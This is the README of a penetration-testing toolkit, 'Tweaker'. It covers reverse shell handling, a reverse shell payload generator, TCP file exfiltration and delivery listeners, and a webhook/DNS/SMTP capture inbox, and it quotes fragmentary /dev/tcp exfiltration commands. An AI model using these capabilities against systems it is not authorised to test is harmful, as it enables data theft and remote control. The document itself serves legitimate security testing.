# Tweaker

All-in-one web toolkit for CTF competitions and penetration testing. Single binary, zero dependencies, works in air-gapped environments.

## Features

**File Share** - upload, download, browse and manage files through the web UI. Right-click any file to get ready-made download commands for the target (wget, curl, certutil, PowerShell, python, php, /dev/tcp, nc). Public `/dl/` endpoint serves files without auth for easy target retrieval. Right-click `Copy URL` copies the percent-encoded download link. The Host / IP setting in Settings may carry a scheme (`https://host:port`), which the download links use, defaulting to the scheme of the page.

**TCP Catch & Serve** - one-click TCP listeners for file exfiltration (`cat file > /dev/tcp/...`) and delivery (`cat < /dev/tcp/...`) when HTTP isn't available on the target.

**Reverse Shell Manager** - built-in TCP listener accepts reverse shells and bridges them to the browser via WebSocket. Features:
- **xterm.js terminal** - full ANSI rendering, cursor positioning, colors, Ctrl+C/D/Tab, clipboard
- **Multiple tabs** - connect to several shells simultaneously, switch between them
- **Output buffer** - 64KB ring buffer per session, reconnect without losing history
- **Fullscreen mode** - toggle for focused work
- **Command templates** - one-click paste of common commands (PTY upgrade, LinPEAS, SUID search, etc.), editable via API
- **Download/Upload buttons** - paste transfer commands directly into the active shell

**Shell Generator** - built-in reverse shell payload generator with 30+ templates (Bash, Netcat, Socat, Python, PHP, Perl, Ruby, PowerShell, etc.), filterable by OS, with configurable IP/port/shell.

**File Viewer** - chunked text/hex preview with interactive hex dump (byte highlight on hover), lazy-loading for large files.

**Webhook inbox** - leased names under a domain the operator owns; requests to a lease host, DNS queries for a lease and mail to a lease are captured and shown live in the inbox; each lease answers with a configured static response, per-path routes or a file from the file share; an authoritative DNS server serves the zone and the TXT records for DNS-01; mail to `<anything>@<lease>.<domain>` is kept with its headers and text.

## Quick Start

Download a binary from [Releases](https://github.com/SelfScriptKiddies/tweaker/releases) or build from source:

```bash
make build
```

Then:

```bash
# Generate default config
./tweaker --init

# Edit to taste
vim config.yaml

# Run
./tweaker
```

If no `config.yaml` is found, the server starts with defaults (port 8080, random password printed to stdout).

## Configuration

`./tweaker --init` generates a `config.yaml` with all options:

```yaml
server:
  host: "0.0.0.0"
  port: 8080

log:
  level: "info"          # debug, info, warn, error
  env: "local"           # local, prod

auth:
  username: "admin"
  password: ""           # auto-generated if empty (printed to stdout)
  secret_cookie: ""      # auto-generated if empty

files:
  directory: "./files"   # file storage directory

shells:
  listen_port: 4444      # TCP port for reverse shell connections

templates:
  file: "templates.yaml" # command templates file (created on first run)

hooks:
  enabled: false         # webhook inbox: leases with HTTP, DNS and SMTP capture
  domain: ""             # zone this instance owns, leases are <label>.<domain>
  management_host: ""    # default tweaker.<domain>
  public_ip: ""          # IPv4 answered for leases and shown in the UI
  public_ipv6: ""
  ns: []                 # default ns1.<domain> and ns2.<domain>
  tls_cert: ""           # wildcard certificate for *.<domain>, PEM
  tls_key: ""
  http_addr: ":80"
  https_addr: ":443"
  dns_addr: ":53"
  smtp_addr: ":25"
  smtp_sessions: 64           # concurrent SMTP sessions, the next connection gets 421
  db_path: "./data/hooks.db"
  retention_hours: 168
  max_body_bytes: 1048576    # HTTP request body kept per event
  max_message_bytes: 10485760
  max_store_bytes: 536870912 # encoded event records and bodies
```

With `hooks.enabled`, `hooks.domain` is required and `hooks.db_path` must stay outside `files.directory`. An empty `hooks.dns_addr` or `hooks.smtp_addr` turns that listener off; `hooks.public_ip` must be set for DNS and mail answers to carry an address.

Use `-c path/to/config.yaml` to specify a custom config path.

## Webhook inbox

A lease is a label under `hooks.domain`, so with `hooks.domain: "example.com"` the name `demo.example.com` is one lease. Captured HTTP requests to a lease host, logged DNS queries for a lease and accepted SMTP messages for `<anything>@<lease>.<domain>` are stored for `retention_hours` and shown live in the Webhooks tab. The Response tab sets what a lease answers: a default response, per-path routes, or a file from the file share. Select a lease for its Response and DNS tabs (the lease's TXT records), or All for the Zone tab (the zone's `_`-prefixed TXT records). The inbox keeps the last 1000 rows in the browser.

Other controls: the CORS checkbox on the Response tab adds `Access-Control-Allow-Origin: *` and answers preflights with 204; the Body kind select serves a file from the file share. `Show non-printables` in the event detail shows line endings and control bytes as escapes. The inbox has `Pause`, the protocol filter, `Load older`, and `Clear` (which removes the selected lease's events after a confirm); All mode lists every lease's events with a Lease column. `Copy DNS` and `Copy mail` copy the lease's name and `inbox@<lease>.<domain>`. A random lease exists after the first start. The usage line shows `N dropped` when DNS events found the commit queue full. TXT records are limited to 10 strings of 200 bytes per lease and 10 names of 5 values per zone.

### Quick start on a VPS

Set these fields in `config.yaml` (run `./tweaker --init` to generate one):

```yaml
hooks:
  enabled: true
  domain: "example.com"       # the zone this server owns
  public_ip: "203.0.113.10"   # IPv4 answered for leases
  http_addr: ":80"
  https_addr: ":443"
  dns_addr: ":53"
  smtp_addr: ":25"

auth:
  password: "a-long-random-password"
```

`hooks.management_host` defaults to `tweaker.<domain>` and `hooks.ns` to `ns1.<domain>` and `ns2.<domain>`.

```bash
./tweaker -c config.yaml
```

Open `http://tweaker.<domain>/` (or `https://tweaker.<domain>/` with a certificate), log in, and open the Webhooks tab. The first login needs `tweaker.<domain>` to resolve: either delegate the domain as described under DNS first, or add a hosts-file entry pointing `tweaker.<domain>` at the server. The server routes by the Host header, so `http://<ip>/` returns 404 even on the right port, and with hooks enabled the management UI listens on `hooks.http_addr` (default 80), not `server.port`. Click `+ New` to create a lease (leave the name empty for a random label), select it, and click `Copy URL`.

For a local check without a public IP, replace the `hooks` block of the VPS config with this one (`enabled: true` stays) and restart:

```yaml
hooks:
  enabled: true
  domain: "example.test"
  http_addr: "127.0.0.1:8080"
  dns_addr: "127.0.0.1:5353"
  smtp_addr: "127.0.0.1:2525"
```

To use the UI, make `tweaker.example.test` resolve: add `127.0.0.1 tweaker.example.test` to the hosts file and open `http://tweaker.example.test:8080/`. To create the lease `demo` from the command line instead (Basic auth with the configured login; the API needs the JSON content type):

```bash
curl -u admin:<password> -H 'Host: tweaker.example.test' -H 'Content-Type: application/json' -d '{"label":"demo"}' http://127.0.0.1:8080/api/hooks/leases
```

```bash
dig @127.0.0.1 -p 5353 demo.example.test A
```

Without `public_ip` the query returns NOERROR with the SOA in the authority section and no A record. A lease request to a local port needs the Host header, for example `curl -H 'Host: demo.example.test' http://127.0.0.1:8080/`.

### DNS

At the registrar, delegate `<domain>` to `ns1.<domain>` and `ns2.<domain>` (or the `ns` names from the config). Both need glue A records at the parent zone pointing at `public_ip`; this one server answers for both names. The zone answers:

- the apex, the `ns` names, `mx.<domain>` and the management host with the public addresses (`public_ip` for A, `public_ipv6` for AAAA), with SOA and NS at the apex
- a lease name with A, AAAA, MX `0 mx.<domain>` and its TXT records
- any name under an existing lease with A and AAAA pointing at the public addresses, TTL 0
- a single `_`-prefixed label under the apex with the matching TXT records from the Zone tab
- NXDOMAIN for any other name in the zone (the 10-label limit counts the lease label, so at most 9 labels fit under a lease, and the name relative to the zone is capped at 253 bytes), REFUSED for names outside the zone; no recursion and AXFR is refused

A known name asked for a type it has no record for answers NOERROR with the SOA in the authority section. Records other than names under a lease have TTL 30, so a deleted lease name can stay cached for 30 seconds; names under a lease have TTL 0. A name under a lease resolves and its DNS query is logged, but an HTTP request to that name answers 404 and is not captured.

Malformed queries get FORMERR, non-query opcodes NOTIMP, and EDNS versions other than 0 BADVERS.

Lease labels are 1 to 63 characters of lowercase letters, digits and hyphens, with no leading or trailing hyphen; `mx`, `www`, the management host's label and the `ns` labels are reserved. Every query for a name under a lease is logged, as is every A, AAAA and TXT query for a lease name; MX, SOA and NS queries at the lease name itself are not logged.

### TLS

A wildcard certificate for `*.<domain>` and `<domain>` covers the management host (`tweaker.<domain>`) and every lease host, and the SMTP server (`mx.<domain>`) uses the same certificate for STARTTLS. Obtain it with DNS-01: add a record named `_acme-challenge` in the Zone tab with the value the CA shows, point `tls_cert` and `tls_key` at the PEM files, and restart. `SIGHUP` reloads the certificate without a restart.

With a certificate the management host answers on `https_addr` and the plain port answers 301 to it; lease hosts answer on both HTTP and HTTPS, and the SMTP port offers STARTTLS. Without a certificate everything runs over plain HTTP, there is no warning in the UI, the login and the session cookie travel in the clear, and the cookie is sent without the `Secure` flag. Use a certificate, or keep the management port private.

### Mail

Port 25 must reach `smtp_addr` inbound (check the provider's policy). Nothing is ever sent by this server, so an outbound block does not matter. Every lease has an MX pointing at `mx.<domain>`, so mail for `<anything>@<lease>.<domain>` arrives once the zone is delegated and `public_ip` is set.

The receiver has no AUTH and does not relay. The first accepted recipient binds the message to its lease; a later RCPT for another lease gets 550 5.7.1. The message is kept as received (`event-<id>.eml`) with its envelope, and the detail shows the parsed headers, parts and text. The event record keeps up to 32 headers (8 per name, 1024 bytes each) from Subject, From, To, Cc, Date and Message-ID; the parsed subject is capped at 300 bytes. The size limit is inclusive: a message at or over `max_message_bytes` (default 10 MiB) is rejected with 552, and a message just under 10 MiB must arrive within the 60 s read timeout (about 1.4 Mbit/s). STARTTLS is offered only when a certificate is configured.

### Ports and firewall

| Field | Default | Port | Notes |
|-------|---------|------|-------|
| `hooks.http_addr` | `:80` | TCP 80 | management host and lease hosts |
| `hooks.https_addr` | `:443` | TCP 443 | management host and lease hosts, when a certificate is configured |
| `hooks.dns_addr` | `:53` | UDP and TCP 53 | authoritative DNS; empty turns it off |
| `hooks.smtp_addr` | `:25` | TCP 25 | mail; empty turns it off |
| `shells.listen_port` | 4444 | TCP 4444 | reverse shells |

Bind failures of DNS or SMTP are logged and shown as `failed`; the process continues. A bind failure of HTTP or HTTPS stops the process at startup. Opening the management port to the world is the operator's choice; it is protected by the login. Ports below 1024 (80, 443, 53, 25) need root or `CAP_NET_BIND_SERVICE`.

### Limits

| Code | Cause | Stored |
|------|-------|--------|
| 250 | Message accepted and stored before the reply | yes |
| 452 | Sixth recipient in one message (limit 5) | nothing |
| 421 | Session beyond `smtp_sessions` (default 64, range 1 to 1024, counted at EHLO/HELO); also an idle timeout | nothing |
| 550 | Unknown lease or foreign domain (`5.1.1`); recipient on another lease (`5.7.1`) | nothing |
| 552 | Message at or over `max_message_bytes` (default 10 MiB), advertised as `SIZE` | nothing |
| 554 | DATA without a valid recipient | nothing |
| 500 | Command line over 2000 bytes (`500 Too long line`, connection closes); DATA line longer than 2000 bytes (`5.5.2`) | nothing |
| 502 | DATA before RCPT TO (library reply) | nothing |
| 451 | Event store failed, commit queue full or read failure | nothing |

An HTTP request body over `max_body_bytes` (default 1 MiB) is kept truncated with a 413 answer. The capture answers 503 while the event store is failed or cannot record the event. Up to 512 concurrent requests across all lease hosts are served; beyond that the answer is 503.

A lease response status is 200 to 599, the delay is 0 to 10000 ms, a lease has at most 100 routes, and a static body is at most 256 KiB. A file response must use status 200 and a relative path without `.` or `..` segments inside `files.directory`; it is served with Range and HEAD, and a missing file answers 404.

Deleting a lease (`Delete lease <label>?` in the UI or `DELETE /api/hooks/leases/{label}`) also deletes all of its captured events.

### Memory

The event store (`db_path`) is bounded by `max_store_bytes` (default 512 MiB), counted over the encoded event records and bodies, with the oldest events purged first; `retention_hours` (default 168) purges by age. Purge runs at startup and every minute, so usage can exceed `max_store_bytes` between purges, and the database file does not shrink after a purge.

The process: a rough estimate is about `smtp_sessions` x `max_message_bytes` x 3 for mail in flight, plus 512 x `max_body_bytes` for HTTP capture bodies, plus a fixed base; with the defaults (64 x 10 MiB x 3 plus 512 x 1 MiB) that is about 2.4 GiB before the base.

The browser: the inbox keeps the last 1000 rows.

### Recipes

The curl command uses `https://` and needs a certificate (use `http://` without one); the mail commands use port 25, the default `hooks.smtp_addr`.

```bash
# a webhook against a lease host
curl -i -X POST -H 'Content-Type: application/json' -d '{"order":42}' https://demo.<domain>/hook

# a local DNS check when dns_addr is a high port
dig @127.0.0.1 -p 5353 demo.<domain> TXT

# a mail without any mail client
python3 -c "import smtplib; s=smtplib.SMTP('<host>', 25); s.ehlo(); s.mail('sender@example.org'); s.rcpt('qa@demo.<domain>'); print(s.data(b'Subject: hello\r\n\r\nfrom the target\r\n'))"

# with swaks when it is installed
swaks --to qa@demo.<domain> --server <host> --from sender@example.org

# the STARTTLS handshake when a certificate is configured
openssl s_client -starttls smtp -connect mx.<domain>:25
```

### Troubleshooting

- A pill reads `off`: the listener is disabled by config (empty `hooks.dns_addr` or `hooks.smtp_addr`; HTTPS is off when no certificate is set).
- A pill reads `down`: the listener has not started or has shut down.
- A pill reads `failed`: the listener's bind failed or the listener stopped after startup, for every protocol, and the error is written under the pills as `<NAME> failed: <error>`.
- The status line says the event store failed and lease hosts answer 503: the database at `db_path` could not be opened; check permissions and disk.
- 421 on mail: the session cap (`smtp_sessions`) is reached, or the connection was idle longer than 60 s.
- `Lease names answer no address: hooks.public_ip is not set.`: set `hooks.public_ip`.
- Names do not resolve: the registrar delegation and glue records have not propagated yet.
- A message is cut at 451 after a minute: the sender was slower than the 60 s read timeout allows.
- `Could not refresh. Retrying.` in the inbox: the event request failed or timed out (15 s); the inbox retries on the next poll.
- `This changed elsewhere. Reopen the tab to load the latest version.` on save: another tab or session changed the lease or zone; reopen the tab to load the latest revision.

### Security notes

- Lease hosts are public and unauthenticated by design: anyone who knows or guesses a lease name can send requests to it.
- Captured content is shown as text, never rendered as HTML.
- A route that serves a file makes that file public under that path.
- Keep `db_path` outside `files.directory`; the config rejects it.
- The management host requires the login and sends its cookie with `SameSite=Strict` and `HttpOnly`; the cookie is `Secure` only on TLS.
- On plain HTTP the login password and the session cookie travel in the clear.

## Building

```bash
make build           # local binary -> bin/tweaker
make release-all     # all platforms (linux/mac/windows, amd64/arm64)
make release-linux   # linux amd64 + arm64 only
```

All binaries are static (`CGO_ENABLED=0`), stripped, and embed all frontend assets.

## API

| Method | Endpoint | Description |
|--------|----------|-------------|
| `GET` | `/api/files?path=` | List directory |
| `POST` | `/api/files/upload?path=` | Upload file (multipart) |
| `POST` | `/api/files/mkdir` | Create directory |
| `DELETE` | `/api/files?path=` | Delete file/directory |
| `POST` | `/api/files/rename` | Rename file/directory |
| `GET` | `/api/files/download?path=` | Download file |
| `GET` | `/api/files/preview?path=&mode=&offset=` | Chunked preview (text/hex) |
| `POST` | `/api/files/serve` | Serve file over one-shot TCP port |
| `POST` | `/api/files/catch` | Catch incoming file over TCP |
| `GET` | `/api/shells` | List active shell sessions |
| `DELETE` | `/api/shells/{id}` | Kill shell session |
| `POST` | `/api/shells/listener` | Restart shell listener on new port |
| `GET` | `/ws/shell/{id}` | WebSocket terminal bridge |
| `GET` | `/api/templates` | List command templates |
| `POST` | `/api/templates` | Add command template |
| `DELETE` | `/api/templates` | Delete command template |
| `GET` | `/api/hooks/status` | Webhook inbox status and protocol state |
| `GET` | `/api/hooks/leases` | List leases |
| `POST` | `/api/hooks/leases` | Create lease |
| `GET` | `/api/hooks/leases/{label}` | Get lease |
| `PUT` | `/api/hooks/leases/{label}` | Update lease |
| `DELETE` | `/api/hooks/leases/{label}` | Delete lease and its captured events |
| `GET` | `/api/hooks/zone` | Get zone TXT records |
| `PUT` | `/api/hooks/zone` | Set zone TXT records |
| `GET` | `/api/hooks/events` | List captured events |
| `DELETE` | `/api/hooks/events` | Clear events for a lease |
| `GET` | `/api/hooks/events/{id}` | Get event detail |
| `DELETE` | `/api/hooks/events/{id}` | Delete event |
| `GET` | `/api/hooks/events/{id}/raw` | Download raw event body |
| `GET` | `/dl/*` | Public file download (no auth) |

## Stack

- **Backend**: Go 1.24, `net/http` mux, gorilla/websocket, zap logger, bbolt for the inbox store, miekg/dns for the authoritative server, go-smtp for the receiver
- **Frontend**: Vanilla JS, xterm.js 5.5 (embedded), JetBrains Mono
- **Build**: Single static binary (`CGO_ENABLED=0`), all assets embedded via `go:embed`
